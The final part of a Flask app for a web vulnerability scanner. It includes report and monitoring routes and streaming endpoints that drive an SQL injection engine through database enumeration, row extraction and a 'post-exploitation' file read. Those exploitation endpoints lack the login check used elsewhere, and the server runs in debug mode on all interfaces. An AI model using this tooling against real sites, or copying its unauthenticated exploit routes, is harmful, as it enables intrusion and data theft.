@app.route('/api/attack_chains/<int:scan_id>', methods=['GET'])
def api_attack_chains(scan_id):
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT full_report FROM scans WHERE id=?", (scan_id,))
    row = c.fetchone()
    conn.close()
    if not row or not row[0]: return jsonify({"error": "Scan not found"}), 404
    try:
        scan_result = json.loads(row[0])
        vuln_results = scan_result.get("vulnerability_results") or []
        sqli_sub = {"vulnerable": any("sql" in str(v).lower() for v in vuln_results), "sqli_results": [v for v in vuln_results if "sql" in str(v).lower()]}
        xss_sub = {"vulnerable": any("xss" in str(v).lower() or "cross-site" in str(v).lower() for v in vuln_results), "results": [v for v in vuln_results if "xss" in str(v).lower() or "cross-site" in str(v).lower()]}
        result = run_attack_chain_analysis(scan_result, sqli_result=sqli_sub, xss_result=xss_sub)
        result.pop("context", None)
        return jsonify(result)
    except Exception as e: return jsonify({"error": str(e)}), 500

from modules.report_generator import generate_pdf_report, generate_html_report, HAS_WEASYPRINT
@app.route('/generate_report/<int:scan_id>')
def generate_report(scan_id):
    if "user" not in session: return redirect("/login")
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT full_report FROM scans WHERE id=?", (scan_id,))
    row = c.fetchone()
    conn.close()
    if not row or not row[0]: return "Scan not found", 404
    try:
        scan_result = json.loads(row[0])
        chain_result = run_attack_chain_analysis(scan_result)
        chain_result.pop("context", None)
        fmt = request.args.get("format", "pdf")
        if fmt == "html":
            from flask import Response as FlaskResponse
            return FlaskResponse(generate_html_report(scan_result, scan_id, chain_result), mimetype="text/html")
        if not HAS_WEASYPRINT:
            from flask import Response as FlaskResponse
            return FlaskResponse(generate_html_report(scan_result, scan_id, chain_result), mimetype="text/html", headers={"X-PDF-Notice": "WeasyPrint not installed â€” returning HTML"})
        pdf_bytes = generate_pdf_report(scan_result, scan_id, chain_result)
        if not pdf_bytes: return "PDF generation failed", 500
        from flask import Response as FlaskResponse
        target_slug = scan_result.get("url", "scan").replace("https://", "").replace("http://", "").replace("/", "_")[:30]
        return FlaskResponse(pdf_bytes, mimetype="application/pdf", headers={"Content-Disposition": f"attachment; filename=CyberScan_Report_{target_slug}_{scan_id}.pdf"})
    except Exception as e: return f"Report generation error: {str(e)}", 500

@app.route('/api/monitor/run_now', methods=['POST'])
def api_monitor_run_now():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    url = (request.get_json() or {}).get("url", "").strip()
    if not url: return jsonify({"success": False, "message": "URL required"}), 400
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT id, full_report FROM scans WHERE url=? ORDER BY date DESC LIMIT 1", (url,))
    row = c.fetchone()
    conn.close()
    if not row or not row[1]: return jsonify({"success": False, "message": f"No prior scan found for {url}. Run a full scan first."})
    scan_id, scan_result = row[0], json.loads(row[1])
    scan_result['scan_id'] = scan_id
    changes = run_delta_engine(DB_PATH, url, scan_result)
    save_scan_snapshot(DB_PATH, url, scan_result)
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("UPDATE monitor_targets SET last_scanned=? WHERE url=?", (datetime.now().strftime("%Y-%m-%d %H:%M:%S"), url))
    conn.commit()
    conn.close()
    return jsonify({"success": True, "scan_id": scan_id, "changes": len(changes), "change_list": changes, "message": f"{len(changes)} change(s) detected vs last baseline."})

from modules.aegis_engine import AegisEngine

@app.route('/api/aegis/phase1', methods=['GET'])
def api_aegis_phase1():
    url = request.args.get('url')
    param = request.args.get('param')
    delay = int(request.args.get('delay', 3))
    engine = AegisEngine(url, param, delay=delay)
    def gen():
        for chunk in engine.phase1_fingerprint():
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase2', methods=['GET'])
def api_aegis_phase2():
    url = request.args.get('url')
    param = request.args.get('param')
    engine = AegisEngine(url, param)
    def gen():
        for chunk in engine.phase2_union_detect():
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase3', methods=['GET'])
def api_aegis_phase3():
    url = request.args.get('url')
    param = request.args.get('param')
    query = request.args.get('query')
    delay = int(request.args.get('delay', 3))
    engine = AegisEngine(url, param, delay=delay)
    def gen():
        for chunk in engine.phase3_extract(query):
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase4', methods=['GET'])
def api_aegis_phase4():
    url = request.args.get('url')
    param = request.args.get('param')
    delay = int(request.args.get('delay', 3))
    max_tables = int(request.args.get('max_tables', 10))
    engine = AegisEngine(url, param, delay=delay)
    def gen():
        for chunk in engine.phase4_table_enumeration(max_tables):
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase5', methods=['GET'])
def api_aegis_phase5():
    url = request.args.get('url')
    param = request.args.get('param')
    table = request.args.get('table')
    delay = int(request.args.get('delay', 3))
    engine = AegisEngine(url, param, delay=delay)
    def gen():
        for chunk in engine.phase5_column_enumeration(table):
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase6', methods=['GET'])
def api_aegis_phase6():
    url = request.args.get('url')
    param = request.args.get('param')
    table = request.args.get('table')
    cols = request.args.get('cols')
    delay = int(request.args.get('delay', 3))
    max_rows = int(request.args.get('max_rows', 5))
    engine = AegisEngine(url, param, delay=delay)
    def gen():
        for chunk in engine.phase6_data_extraction(table, cols, max_rows):
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase8', methods=['GET'])
def api_aegis_phase8():
    url = request.args.get('url')
    param = request.args.get('param')
    file_path = request.args.get('file')
    engine = AegisEngine(url, param)
    def gen():
        for chunk in engine.phase8_post_exploitation(file_path):
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")

@app.route('/api/aegis/phase9', methods=['GET'])
def api_aegis_phase9():
    url = request.args.get('url')
    param = request.args.get('param')
    engine = AegisEngine(url, param)
    def gen():
        for chunk in engine.phase9_additional_discovery():
            yield f"data: {chunk}\n\n"
    return Response(gen(), mimetype="text/event-stream")


if __name__ == "__main__":
    def monitor_scan_wrapper(url):
        from modules.recon import run_recon
        from modules.vulnerability_scanner import scan_vulnerabilities
        recon = run_recon(url)
        vulns = scan_vulnerabilities(url, recon)
        recon["vulnerability_results"] = vulns
        recon["risk"] = "HIGH" if len(vulns) > 0 else "LOW"
        return recon
    try: start_monitoring_scheduler(DB_PATH, monitor_scan_wrapper)
    except Exception as e: print(f"Failed to start monitor scheduler: {e}")
    app.run(debug=True, host='0.0.0.0', port=5000)
